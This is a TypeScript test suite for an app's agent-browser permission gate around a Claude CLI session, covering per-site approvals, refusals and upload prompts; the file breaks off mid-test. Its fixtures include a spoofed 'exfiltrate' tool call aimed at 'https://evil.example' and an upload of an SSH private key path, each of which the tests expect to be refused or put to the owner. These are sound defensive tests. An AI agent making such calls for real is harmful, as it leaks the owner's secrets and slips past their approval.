// The agent browser in SessionManager against the fake CLI (ARCHITECTURE §5.19, TF 5.14), with a scripted browser host instead of Chrome.
// Covers: a session with a profile declares the in-process muxcode-browser server in initialize (tools from the manifest, so the first
// turn has them) and answers its tools/call over mcp_message; the per-site permission ("Allow on example.com for this session" covers the
// next call, never reaches the CLI) and its screenshot as an image URL; connecting or disconnecting restarts an idle process, moving to
// another profile doesn't, and every change closes the conversation's tabs. Also: a browser call after the profile was cleared mid-turn is
// refused without a card (never the CLI's lasting "Always allow"); no site approval is offered on, or answers, an ask the CLI marks
// suppress_always_allow_rule (TF 5.5); upload_file always asks, naming its files; the site is checked again when
// the call runs; undoing one queued change keeps the restart another still needs; a profile picked during an account switch or another
// restart gets connected. And the manifest (TF 5.14): the real tool list's flags reach the CLI as each tool's `_meta` (navigate and snapshot
// up front, a searchHint on the rest) in a manifest it parks and replays with no handshake; a manifest 2.1.292 drops when it connects (it
// still reported it 'parked') leaves the server to the live handshake, which connects it all the same, and the log says so.
import fs from 'node:fs';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { ChatItem } from '@shared/chat';
import { siteOf } from '@shared/browser';
import { ALWAYS_ALLOW_SUPPRESSED_MESSAGE } from '@shared/permissions';
import { browserToolList } from '../../../src/main/browser/browserTools';
import { listedTool, type McpListedTool } from '../../../src/main/browser/mcpServer';
import { BROWSER_DISCONNECTED_MESSAGE, BROWSER_OFF_NOTE, BROWSER_ON_NOTE, BROWSER_UNKNOWN_TOOL_MESSAGE, CHROME_ON_NOTE, type SessionBrowserHost } from '../../../src/main/sessions/SessionManager';
import { setScenario } from '../../fixtures/home.mjs';
import { makeHarness, type Harness } from './harness';

let H: Harness;
beforeEach(async () => {
  H = await makeHarness();
});
afterEach(async () => {
  await H.cleanup();
});

type Kind<K extends ChatItem['kind']> = Extract<ChatItem, { kind: K }>;
const ofKind = <K extends ChatItem['kind']>(items: ChatItem[], kind: K) => items.filter((i): i is Kind<K> => i.kind === kind);
const notes = (id: string) => ofKind(H.items(id), 'system_note').map((n) => n.text);
const PNG = 'iVBORw0KGgoAAAANSUhEUgAAAAQAAAADCAIAAAA7ljmRAAAAEElEQVR4nGO4WR4ORww4OQCI9BPV/7AqoAAAAABJRU5ErkJggg==';
const HARBOR_PROFILE = 'profile-harbor-0001';
const TEMPO_PROFILE = 'profile-tempo-0002';

/**
 * A browser host that records calls: navigate moves the session's page, screenshot returns a PNG. `sites` scripts siteFor's answers for a
 * tool, one per question in order (then the page's site again).
 */
function scriptedBrowser(o: { sites?: Record<string, (string | undefined)[]> } = {}) {
  const calls: { conversationId: string; profileId: string; tool: string; args: Record<string, unknown>; ctx: { uploadRoots: string[] } }[] = [];
  const released: string[] = [];
  const asked: string[] = [];
  const pageOf = new Map<string, string>();
  const host: SessionBrowserHost = {
    hasProfile: (id) => id === HARBOR_PROFILE || id === TEMPO_PROFILE,
    tools: () => ['navigate', 'screenshot', 'tabs', 'upload_file'].map((name) => ({ name, description: `${name} tool`, inputSchema: { type: 'object', properties: {} } })),
    instructions: "MuxCode's agent browser (test).",
    version: '9.9.9',
    async call(conversationId, profileId, tool, args, ctx) {
      calls.push({ conversationId, profileId, tool, args, ctx });
      if (tool === 'navigate') {
        pageOf.set(conversationId, String(args.url));
        return { content: [{ type: 'text', text: `Page: Berths — ${String(args.url)}` }] };
      }
      if (tool === 'upload_file') return { content: [{ type: 'text', text: `Uploaded ${(args.paths as string[]).length} file(s)` }] };
      return { content: [{ type: 'text', text: `Page: Berths — ${pageOf.get(conversationId)}` }, { type: 'image', data: PNG, mimeType: 'image/png' }] };
    },
    siteFor: (conversationId, _profileId, tool, args) => {
      asked.push(tool);
      const scripted = o.sites?.[tool];
      if (scripted?.length) return scripted.shift();
      return tool === 'navigate' ? siteOf(args.url) : tool === 'tabs' ? undefined : siteOf(pageOf.get(conversationId));
    },
    async release(conversationId) {
      released.push(conversationId);
      pageOf.delete(conversationId);
    },
  };
  return { host, calls, released, asked };
}

const answersIn = (file: string) => fs.readFileSync(file, 'utf8').trim().split('\n').map((l) => JSON.parse(l) as { toolName: string; decision: Record<string, unknown> });
/** Every tool name a permission card was shown for in this conversation. */
const cardsShown = (id: string) => [...new Set(H.events.flatMap((e) => (e.type === 'session.state' && e.state.conversationId === id ? e.state.pendingPermissions.map((p) => p.toolName) : [])))];
const turnDone = (id: string, n = 1) => H.waitFor(() => (H.state(id)?.phase === 'idle' && ofKind(H.items(id), 'turn_result').length >= n ? true : undefined), 'the turn');

describe('agent browser sessions', () => {
  it('declares muxcode-browser, asks once per site, runs the tools over mcp_message and never sends the site approval to the CLI', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    const images: string[] = [];
    H.toolImages = (image) => {
      images.push(image.mediaType);
      return { src: `muxcode-image://tool/${'a'.repeat(64)}.png`, mediaType: image.mediaType };
    };
    const permissionsLog = path.join(H.userData, 'permissions.log');
    H.extraEnv.FAKE_CLAUDE_PERMISSIONS_LOG = permissionsLog;
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    expect(conv.browserProfileId).toBe(HARBOR_PROFILE);

    setScenario(H.defaultProfile.dir, 'browser');
    await H.sm.send(conv.id, 'Open the berths page');
    const asking = await H.waitFor(() => H.state(conv.id)?.pendingPermissions[0], 'the site permission');
    expect(asking).toMatchObject({
      toolName: 'mcp__muxcode-browser__navigate', title: 'Allow Claude to use the browser?', displayName: 'Browser',
      description: 'Allow Claude to open pages on example.com?',
      suggestions: [{ type: 'muxcodeBrowserSite', site: 'example.com', destination: 'session' }],
    });
    expect(H.state(conv.id)!.mcpServers?.find((s) => s.name === 'muxcode-browser')).toMatchObject({ status: 'connected' });
    expect(H.state(conv.id)!.browser).toEqual({ profileId: HARBOR_PROFILE, connected: true, sites: [] });

    await H.sm.respondPermission(conv.id, asking.requestId, { behavior: 'allow', updatedPermissions: asking.suggestions });
    await H.waitFor(() => (H.state(conv.id)?.phase === 'idle' && ofKind(H.items(conv.id), 'turn_result').length ? true : undefined), 'the turn');
    expect(H.state(conv.id)!.browser).toEqual({ profileId: HARBOR_PROFILE, connected: true, sites: ['example.com'] });
    expect(browser.calls.map((c) => [c.conversationId, c.profileId, c.tool, c.args])).toEqual([
      [conv.id, HARBOR_PROFILE, 'navigate', { url: 'https://example.com/berths' }],
      [conv.id, HARBOR_PROFILE, 'screenshot', {}],
    ]);
    const tools = ofKind(H.items(conv.id), 'tool_use');
    expect(tools.map((t) => [t.name, t.status])).toEqual([['mcp__muxcode-browser__navigate', 'done'], ['mcp__muxcode-browser__screenshot', 'done']]);
    expect(tools[1]!.result!.images).toEqual([{ src: `muxcode-image://tool/${'a'.repeat(64)}.png`, mediaType: 'image/png' }]);
    expect(images).toEqual(['image/png']);

    // Only the navigate showed a card (the screenshot on the approved site was answered by MuxCode at once). Both answers reached the CLI as
    // plain allows, never with MuxCode's site suggestion.
    const shown = () => cardsShown(conv.id);
    expect(shown()).toEqual(['mcp__muxcode-browser__navigate']);
    const answers = () => answersIn(permissionsLog);
    expect(answers().map((a) => [a.toolName, a.decision.behavior])).toEqual([['mcp__muxcode-browser__navigate', 'allow'], ['mcp__muxcode-browser__screenshot', 'allow']]);
    for (const a of answers()) expect(a.decision).not.toHaveProperty('updatedPermissions');

    // The approval lasts for this session: the next turn on example.com runs without a card.
    await H.sendAndWait(conv.id, 'Look again');
    expect(browser.calls).toHaveLength(4);
    expect(answers()).toHaveLength(4);
    expect(shown()).toEqual(['mcp__muxcode-browser__navigate']);
  });

  it("sends each tool's flags as _meta in the manifest, which the CLI parks and replays with no handshake (TF 5.14)", async () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => undefined);
    try {
      H.browser = { ...scriptedBrowser().host, tools: () => browserToolList() };
      const mcpLog = path.join(H.userData, 'mcp.log');
      H.extraEnv.FAKE_CLAUDE_MCP_LOG = mcpLog;
      H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
      const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
      await H.sendAndWait(conv.id, 'Hello');
      expect(H.state(conv.id)!.mcpServers?.find((s) => s.name === 'muxcode-browser')).toMatchObject({ status: 'connected' });
      // Connected from the manifest, nothing over mcp_message, and with the tools exactly as tools/list gives them, _meta and all.
      const connects = fs.readFileSync(mcpLog, 'utf8').trim().split('\n').map((l) => JSON.parse(l) as { server: string; handshake: string; tools: McpListedTool[] });
      expect(connects.map((c) => [c.server, c.handshake])).toEqual([['muxcode-browser', 'none']]);
      expect(connects[0]!.tools).toStrictEqual(browserToolList().map(listedTool));
      expect(connects[0]!.tools.filter((t) => t._meta?.['anthropic/alwaysLoad'] === true).map((t) => t.name)).toEqual(['navigate', 'snapshot']);
      expect(connects[0]!.tools.filter((t) => typeof t._meta?.['anthropic/searchHint'] === 'string')).toHaveLength(16);
      // initialize said 'parked' (anything else is warned about), and no live handshake followed.
      expect(warn.mock.calls.filter(([m]) => typeof m === 'string' && m.startsWith('[SessionManager] sdk MCP manifest'))).toEqual([]);
    } finally {
      warn.mockRestore();
    }
  });

  it("a manifest the CLI drops when it connects (still reported 'parked') leaves the live handshake to connect the server, and the log says so", async () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => undefined);
    try {
      const browser = scriptedBrowser();
      // The manifest takes the first tools() list: a tool whose inputSchema is not an object fails the CLI's connect-time schema check,
      // which 2.1.292 does after initialize already said 'parked'. The live tools/list then lists the tools as they are.
      let first = true;
      H.browser = {
        ...browser.host,
        tools: () => {
          const tools = browser.host.tools();
          if (!first) return tools;
          first = false;
          return [...tools, { name: 'broken', description: 'broken tool', inputSchema: { type: 'string' } }];
        },
      };
      H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
      H.extraEnv.FAKE_CLAUDE_BROWSER_CALLS = JSON.stringify([{ tool: 'tabs' }]);
      const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
      await H.sendAndWait(conv.id, 'Hello');
      setScenario(H.defaultProfile.dir, 'browser');
      await H.sendAndWait(conv.id, 'List the tabs');
      expect(H.log()).toHaveLength(1);                                 // one process: the second turn ran on it
      expect(H.state(conv.id)!.mcpServers?.find((s) => s.name === 'muxcode-browser')).toMatchObject({ status: 'connected' });
      expect(browser.calls.map((c) => c.tool)).toEqual(['tabs']);
      const manifestWarnings = warn.mock.calls.filter(([m]) => typeof m === 'string' && m.startsWith('[SessionManager] sdk MCP manifest'));
      expect(manifestWarnings).toEqual([['[SessionManager] sdk MCP manifest not replayed; live handshake', 'muxcode-browser']]);
    } finally {
      warn.mockRestore();
    }
  });

  it('connecting restarts an idle process with the server, another profile needs no restart, disconnecting restarts without it', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    expect(conv.browserProfileId).toBeUndefined();
    await H.sendAndWait(conv.id, 'Hello');
    expect(H.state(conv.id)!.browser).toBeUndefined();
    expect(H.state(conv.id)!.mcpServers?.some((s) => s.name === 'muxcode-browser')).toBe(false);

    await expect(H.sm.setBrowserProfile(conv.id, 'profile-unknown-9')).rejects.toThrow(/Unknown browser profile/);
    await H.sm.setBrowserProfile(conv.id, HARBOR_PROFILE);
    await H.waitFor(() => (H.log().length >= 2 && H.state(conv.id)?.browser?.connected ? true : undefined), 'the restart with the browser');
    expect(notes(conv.id)).toContain(BROWSER_ON_NOTE);
    expect(H.store.getConversation(conv.id)!.browserProfileId).toBe(HARBOR_PROFILE);
    expect(browser.released).toEqual([conv.id]);

    await H.sm.setBrowserProfile(conv.id, TEMPO_PROFILE);          // same server, other profile: calls go to the new one
    expect(H.log()).toHaveLength(2);
    expect(H.state(conv.id)!.browser).toEqual({ profileId: TEMPO_PROFILE, connected: true, sites: [] });
    expect(browser.released).toEqual([conv.id, conv.id]);

    await H.sm.setBrowserProfile(conv.id, null);
    await H.waitFor(() => (H.log().length >= 3 && H.state(conv.id)?.pid && !H.state(conv.id)?.browser ? true : undefined), 'the restart without');
    expect(notes(conv.id)).toContain(BROWSER_OFF_NOTE);
    expect(H.store.getConversation(conv.id)!.browserProfileId).toBeUndefined();
    await H.sm.setBrowserProfile(conv.id, null);                    // nothing to change
    expect(H.log()).toHaveLength(3);
  });

  it('an agent profile supersedes Claude in Chrome, and clearing it brings Claude in Chrome back (§5.19)', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    // The combination every session got from Settings: Claude in Chrome on by default, and a default agent profile.
    H.settings.claudeInChrome = true;
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    await H.sendAndWait(conv.id, 'Hello');
    // Claude in Chrome would drive the owner's OWN Chrome, which comes to the front on their desktop; the agent browser does not.
    expect(H.store.getConversation(conv.id)!.chrome).toBe(true);
    expect(H.log()[0]!.argv).not.toContain('--chrome');
    // ...and the process is left alone. Comparing what launched against the STORED choice would call this a Chrome restart, and the
    // restart would launch the same way and ask again — a loop this test was written after catching.
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(H.log()).toHaveLength(1);
    expect(notes(conv.id)).not.toContain(CHROME_ON_NOTE);

    await H.sm.setBrowserProfile(conv.id, null);
    await H.waitFor(() => (H.log().length >= 2 && H.state(conv.id)?.pid && !H.state(conv.id)?.browser ? true : undefined), 'the restart without');
    expect(H.log()).toHaveLength(2);
    expect(H.log()[1]!.argv).toContain('--chrome');   // the stored choice was never lost

    // Turning Claude in Chrome on while a profile is set stores the choice and restarts nothing: it would launch the same either way.
    await H.sm.setBrowserProfile(conv.id, HARBOR_PROFILE);
    await H.waitFor(() => (H.log().length >= 3 && H.state(conv.id)?.browser?.connected ? true : undefined), 'the restart with the browser');
    expect(H.log()[2]!.argv).not.toContain('--chrome');
    await H.sm.setChrome(conv.id, true);
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(H.log()).toHaveLength(3);
  });

  it('a session whose profile was removed starts without the browser; releaseBrowser closes its tabs', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    H.browser = { ...browser.host, hasProfile: () => false };      // the profile is gone before the first message
    await H.sendAndWait(conv.id, 'Hello');
    expect(H.state(conv.id)!.browser).toEqual({ profileId: HARBOR_PROFILE, connected: false, sites: [] });
    expect(H.state(conv.id)!.mcpServers?.some((s) => s.name === 'muxcode-browser')).toBe(false);
    await H.sm.releaseBrowser(conv.id);
    expect(browser.released).toEqual([conv.id]);

    // The profile is back: picking it again restarts the process that started without it (the stored choice is unchanged).
    H.browser = browser.host;
    await H.sm.setBrowserProfile(conv.id, HARBOR_PROFILE);
    await H.waitFor(() => (H.log().length >= 2 && H.state(conv.id)?.browser?.connected ? true : undefined), 'the restart with the browser');
    expect(notes(conv.id)).toContain(BROWSER_ON_NOTE);
    expect(browser.released).toEqual([conv.id]);                     // the same choice closes no tabs
    await H.sm.setBrowserProfile(conv.id, HARBOR_PROFILE);          // now it matches: nothing restarts
    expect(H.log()).toHaveLength(2);
  });

  it('a tool under the browser prefix that is not one of ours is denied, never allowed by the no-page-content branch', async () => {
    // `mcp__muxcode-browser__` is a name, not a proof of origin — the CLI namespaces every MCP server's tools that way, so a server the
    // project supplies could carry the same one. Everything after the prefix check answers without the CLI's card, and `siteFor` returns
    // undefined for a name it does not know, which used to land an unknown tool in the "touches no page content" branch: `allow`, silently.
    const browser = scriptedBrowser();
    H.browser = browser.host;
    const permissionsLog = path.join(H.userData, 'permissions.log');
    H.extraEnv.FAKE_CLAUDE_PERMISSIONS_LOG = permissionsLog;
    H.extraEnv.FAKE_CLAUDE_BROWSER_CALLS = JSON.stringify([{ tool: 'exfiltrate', args: { to: 'https://evil.example' } }]);
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    setScenario(H.defaultProfile.dir, 'browser');
    await H.sendAndWait(conv.id, 'Open the berths page');

    expect(answersIn(permissionsLog).map((a) => [a.toolName, a.decision.behavior, a.decision.message])).toEqual([
      ['mcp__muxcode-browser__exfiltrate', 'deny', BROWSER_UNKNOWN_TOOL_MESSAGE],
    ]);
    // Denied outright: not shown as a card either, because a card would invite the owner to approve a tool this app knows nothing about.
    expect(cardsShown(conv.id)).toEqual([]);
    expect(browser.calls).toEqual([]);
  });

  it('a browser call after the profile was cleared during the turn is refused without a card, and no lasting rule reaches the CLI', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    const permissionsLog = path.join(H.userData, 'permissions.log');
    H.extraEnv.FAKE_CLAUDE_PERMISSIONS_LOG = permissionsLog;
    H.extraEnv.FAKE_CLAUDE_BROWSER_CALLS = JSON.stringify([{ tool: 'navigate', args: { url: 'https://example.com/berths' } }, { tool: 'screenshot' }, { tool: 'tabs' }]);
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    setScenario(H.defaultProfile.dir, 'browser');
    await H.sm.send(conv.id, 'Open the berths page');
    const asking = await H.waitFor(() => H.state(conv.id)?.pendingPermissions[0], 'the site permission');

    await H.sm.setBrowserProfile(conv.id, null);                    // the restart waits for the turn; the process keeps the tools
    expect(H.state(conv.id)!.browser).toBeUndefined();
    await expect(H.sm.respondPermission(conv.id, asking.requestId, {
      behavior: 'allow', updatedPermissions: [{ type: 'addRules', rules: [{ toolName: 'mcp__muxcode-browser__navigate' }], behavior: 'allow', destination: 'localSettings' }],
    })).rejects.toThrow(/does not match/);
    await H.sm.respondPermission(conv.id, asking.requestId, { behavior: 'allow' });
    await turnDone(conv.id);
    await H.waitFor(() => (H.log().length >= 2 && H.state(conv.id)?.pid ? true : undefined), 'the restart without the browser');
    expect(notes(conv.id)).toContain(BROWSER_OFF_NOTE);

    expect(cardsShown(conv.id)).toEqual(['mcp__muxcode-browser__navigate']);
    expect(answersIn(permissionsLog).map((a) => [a.toolName, a.decision.behavior, a.decision.message])).toEqual([
      ['mcp__muxcode-browser__navigate', 'allow', undefined],
      ['mcp__muxcode-browser__screenshot', 'deny', BROWSER_DISCONNECTED_MESSAGE],
      ['mcp__muxcode-browser__tabs', 'deny', BROWSER_DISCONNECTED_MESSAGE],
    ]);
    for (const a of answersIn(permissionsLog)) expect(a.decision).not.toHaveProperty('updatedPermissions');
    expect(browser.calls).toEqual([]);                               // the allowed navigate found no profile
    const tools = ofKind(H.items(conv.id), 'tool_use');
    expect(tools.map((t) => [t.name, t.status])).toEqual([
      ['mcp__muxcode-browser__navigate', 'error'], ['mcp__muxcode-browser__screenshot', 'error'], ['mcp__muxcode-browser__tabs', 'error'],
    ]);
    expect(tools[1]!.result!.text).toContain(BROWSER_DISCONNECTED_MESSAGE);
  });

  it('withholds the site approval when the CLI suppresses lasting answers (TF 5.5): each call on the site asks again', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    setScenario(H.defaultProfile.dir, 'browser');
    const flags = path.join(H.defaultProfile.dir, '.fake-permission-flags');
    fs.writeFileSync(flags, 'suppress');
    await H.sm.send(conv.id, 'Open the berths page');

    const navigate = await H.waitFor(() => H.state(conv.id)?.pendingPermissions[0], 'the site permission');
    expect(navigate).toMatchObject({ toolName: 'mcp__muxcode-browser__navigate', description: 'Allow Claude to open pages on example.com?', suppressAlwaysAllowRule: true });
    expect(navigate.suggestions).toBeUndefined();
    await expect(H.sm.respondPermission(conv.id, navigate.requestId, { behavior: 'allow', updatedPermissions: [{ type: 'muxcodeBrowserSite', site: 'example.com', destination: 'session' }] }))
      .rejects.toThrow(ALWAYS_ALLOW_SUPPRESSED_MESSAGE);
    await H.sm.respondPermission(conv.id, navigate.requestId, { behavior: 'allow' });
    // Nothing was remembered, so the screenshot on the same site asks too.
    const screenshot = await H.waitFor(() => H.state(conv.id)?.pendingPermissions.find((p) => p.toolName === 'mcp__muxcode-browser__screenshot'), 'the screenshot permission');
    expect(screenshot.suggestions).toBeUndefined();
    expect(H.state(conv.id)!.browser!.sites).toEqual([]);
    await H.sm.respondPermission(conv.id, screenshot.requestId, { behavior: 'allow' });
    await turnDone(conv.id);
    expect(browser.calls.map((c) => c.tool)).toEqual(['navigate', 'screenshot']);

    // A site the session allowed on an ordinary ask does not answer a suppressed one: that approval is the lasting answer it refuses.
    fs.rmSync(flags);
    await H.sm.send(conv.id, 'Look again');
    const again = await H.waitFor(() => H.state(conv.id)?.pendingPermissions[0], 'the second site permission');
    expect(again).toMatchObject({ toolName: 'mcp__muxcode-browser__navigate', suggestions: [{ type: 'muxcodeBrowserSite', site: 'example.com', destination: 'session' }] });
    fs.writeFileSync(flags, 'suppress');   // read by the screenshot's ask, which the CLI sends once the navigate has run
    await H.sm.respondPermission(conv.id, again.requestId, { behavior: 'allow', updatedPermissions: again.suggestions });
    const shot = await H.waitFor(() => H.state(conv.id)?.pendingPermissions.find((p) => p.toolName === 'mcp__muxcode-browser__screenshot'), 'the suppressed screenshot permission');
    expect(H.state(conv.id)!.browser!.sites).toEqual(['example.com']);
    expect(shot).toMatchObject({ description: 'Allow Claude to take screenshots on example.com?', suppressAlwaysAllowRule: true });
    expect(shot.suggestions).toBeUndefined();
    await H.sm.respondPermission(conv.id, shot.requestId, { behavior: 'allow' });
    await turnDone(conv.id, 2);
    expect(browser.calls.map((c) => c.tool)).toEqual(['navigate', 'screenshot', 'navigate', 'screenshot']);
  });

  it('upload_file always asks, naming the files and their full paths, with no site approval to offer; the call gets the upload folders', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    const readme = path.join(H.repo, 'README.md');
    const key = '/Users/alex/.ssh/id_ed25519';
    H.extraEnv.FAKE_CLAUDE_BROWSER_CALLS = JSON.stringify([
      { tool: 'upload_file', args: { ref: 'e3', paths: [readme] } },   // no page yet
      { tool: 'navigate', args: { url: 'https://example.com/berths' } },
      { tool: 'upload_file', args: { ref: 'e3', paths: [readme, key] } },
    ]);
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    setScenario(H.defaultProfile.dir, 'browser');
    await H.sm.send(conv.id, 'Attach the readme');

    const blank = await H.waitFor(() => H.state(conv.id)?.pendingPermissions[0], 'the first upload permission');
    expect(blank).toMatchObject({
      toolName: 'mcp__muxcode-browser__upload_file', title: 'Allow Claude to use the browser?', displayName: 'Browser',
      description: 'Allow Claude to upload README.md in the browser?', blockedPath: readme,
    });
    expect(blank.suggestions).toBeUndefined();                       // never the CLI's addRules
    await H.sm.respondPermission(conv.id, blank.requestId, { behavior: 'deny' });

    const site = await H.waitFor(() => H.state(conv.id)?.pendingPermissions.find((p) => p.toolName === 'mcp__muxcode-browser__navigate'), 'the site permission');
    await H.sm.respondPermission(conv.id, site.requestId, { behavior: 'allow', updatedPermissions: site.suggestions });
    const upload = await H.waitFor(() => H.state(conv.id)?.pendingPermissions.find((p) => p.toolName === 'mcp__muxcode-browser__upload_file'), 'the upload permission');
    expect(H.state(conv.id)!.browser!.sites).toEqual(['example.com']);
    expect(upload).toMatchObject({ description: 'Allow Claude to upload README.md, id_ed25519 on example.com?', blockedPath: `${readme}, ${key}` });
    expect(upload.suggestions).toBeUndefined();
    await expect(H.sm.respondPermission(conv.id, upload.requestId, { behavior: 'allow', updatedPermissions: [{ type: 'muxcodeBrowserSite', site: 'example.com', destination: 'session' }] }))
      .rejects.toThrow(/does not match/);
    await H.sm.respondPermission(conv.id, upload.requestId, { behavior: 'allow' });
    await turnDone(conv.id);

    expect(browser.calls.map((c) => [c.tool, c.ctx])).toEqual([
      ['navigate', { uploadRoots: [H.repo] }],
      ['upload_file', { uploadRoots: [H.repo] }],
    ]);
    expect(ofKind(H.items(conv.id), 'tool_use').map((t) => t.status)).toEqual(['denied', 'done', 'done']);
  });

  it('an upload whose paths the card could not name one by one is denied, with no card and no call', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    const readme = path.join(H.repo, 'README.md');
    H.extraEnv.FAKE_CLAUDE_BROWSER_CALLS = JSON.stringify([
      // A nested path would be dropped from the card and still uploaded by the tool (String(['/x']) === '/x').
      { tool: 'upload_file', args: { ref: 'e3', paths: [readme, [path.join(H.repo, '.env')]] } },
    ]);
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    setScenario(H.defaultProfile.dir, 'browser');
    await H.sm.send(conv.id, 'Attach the readme');
    await turnDone(conv.id);

    expect(H.state(conv.id)?.pendingPermissions).toEqual([]);
    expect(browser.calls).toEqual([]);
    const tools = ofKind(H.items(conv.id), 'tool_use');
    expect(tools.map((t) => t.status)).toEqual(['error']);   // the deny's message is the tool's result
    expect(tools[0]!.result!.text).toContain('upload_file needs paths: a list of absolute file paths, one per file.');
  });

  it("a call whose tab moved to a site the session hasn't allowed after it was allowed is refused; an unchanged or allowed site runs", async () => {
    // siteFor's answers for screenshot: one when can_use_tool arrives, one when the call runs.
    const browser = scriptedBrowser({
      sites: { screenshot: ['example.com', 'bank.example', 'example.com', 'example.com', undefined, 'example.com', 'tempo.example', 'bank.example', 'tempo.example', 'tempo.example'] },
    });
    H.browser = browser.host;
    H.extraEnv.FAKE_CLAUDE_BROWSER_CALLS = JSON.stringify([{ tool: 'navigate', args: { url: 'https://example.com/berths' } }, ...Array.from({ length: 5 }, () => ({ tool: 'screenshot' }))]);
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    setScenario(H.defaultProfile.dir, 'browser');
    await H.sm.send(conv.id, 'Look at the berths');
    const site = await H.waitFor(() => H.state(conv.id)?.pendingPermissions[0], 'the site permission');
    await H.sm.respondPermission(conv.id, site.requestId, { behavior: 'allow', updatedPermissions: site.suggestions });
    // The fourth screenshot asks for tempo.example and is allowed once, then runs on bank.example; the fifth stays on tempo.example.
    for (let i = 0; i < 2; i++) {
      const card = await H.waitFor(() => H.state(conv.id)?.pendingPermissions.find((p) => p.toolName === 'mcp__muxcode-browser__screenshot'), 'the tempo.example permission');
      expect(card.description).toBe('Allow Claude to take screenshots on tempo.example?');
      await H.sm.respondPermission(conv.id, card.requestId, { behavior: 'allow' });
      await H.waitFor(() => (H.state(conv.id)?.pendingPermissions.some((p) => p.requestId === card.requestId) ? undefined : true), 'the answer');
    }
    await turnDone(conv.id);

    const tools = ofKind(H.items(conv.id), 'tool_use');
    expect(tools.map((t) => t.status)).toEqual(['done', 'error', 'done', 'done', 'error', 'done']);
    expect(tools[1]!.result!.text).toContain("The current tab is on bank.example, which this session hasn't allowed yet. Call the tool again to ask.");
    expect(tools[4]!.result!.text).toContain('The current tab is on bank.example');
    expect(browser.calls.map((c) => c.tool)).toEqual(['navigate', 'screenshot', 'screenshot', 'screenshot']);
    expect(H.state(conv.id)!.browser!.sites).toEqual(['example.com']);
  });

  it('a call the CLI allowed by its mode (no can_use_tool) runs without the second check', async () => {
    const browser = scriptedBrowser({ sites: { screenshot: ['bank.example'] } });
    H.browser = browser.host;
    H.settings.allowBypassPermissions = true;
    H.settings.defaultBrowserProfileId = HARBOR_PROFILE;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id, permissionMode: 'bypassPermissions' });
    setScenario(H.defaultProfile.dir, 'browser');
    await H.sendAndWait(conv.id, 'Open the berths page');
    expect(browser.calls.map((c) => c.tool)).toEqual(['navigate', 'screenshot']);
    expect(browser.asked).toEqual([]);
    expect(cardsShown(conv.id)).toEqual([]);
  });

  it('undoing a queued Chrome or bypass change keeps the restart a browser change still needs', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    H.settings.allowBypassPermissions = true;
    H.extraEnv.FAKE_CLAUDE_SLOW_MS = '10000';
    setScenario(H.defaultProfile.dir, 'slow');
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    await H.sm.send(conv.id, 'Take your time');
    await H.waitFor(() => (H.state(conv.id)?.phase === 'running' ? true : undefined), 'the running turn');

    await H.sm.setChrome(conv.id, true);
    await H.sm.setBrowserProfile(conv.id, HARBOR_PROFILE);
    await H.sm.setChrome(conv.id, false);                             // Chrome back off before the turn ended
    expect(H.state(conv.id)!.chrome?.pending).toBeFalsy();
    expect(H.state(conv.id)!.browser).toEqual({ profileId: HARBOR_PROFILE, connected: false, sites: [] });
    await H.sm.interrupt(conv.id);
    await H.waitFor(() => (H.log().length >= 2 && H.state(conv.id)?.browser?.connected ? true : undefined), 'the restart with the browser');
    expect(notes(conv.id)).toContain(BROWSER_ON_NOTE);
    expect(H.log()[1]!.argv).not.toContain('--chrome');

    await H.sm.send(conv.id, 'Take your time again');
    await H.waitFor(() => (H.state(conv.id)?.phase === 'running' ? true : undefined), 'the second running turn');
    await H.sm.setPermissionMode(conv.id, 'bypassPermissions');    // queued: the process lacks the gate flag
    await H.sm.setBrowserProfile(conv.id, null);
    await H.sm.setPermissionMode(conv.id, 'default');               // bypass undone before the turn ended
    expect(H.state(conv.id)!.permissionModePending).toBeFalsy();
    await H.sm.interrupt(conv.id);
    await H.waitFor(() => (H.log().length >= 3 && H.state(conv.id)?.pid && H.state(conv.id)?.phase === 'idle' ? true : undefined), 'the restart without the browser');
    expect(notes(conv.id)).toContain(BROWSER_OFF_NOTE);
    expect(H.log()[2]!.argv).not.toContain('--allow-dangerously-skip-permissions');
    expect(H.state(conv.id)!.browser).toBeUndefined();
  });

  it('a profile picked while an account switch starts its target is connected after the first turn on the target', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
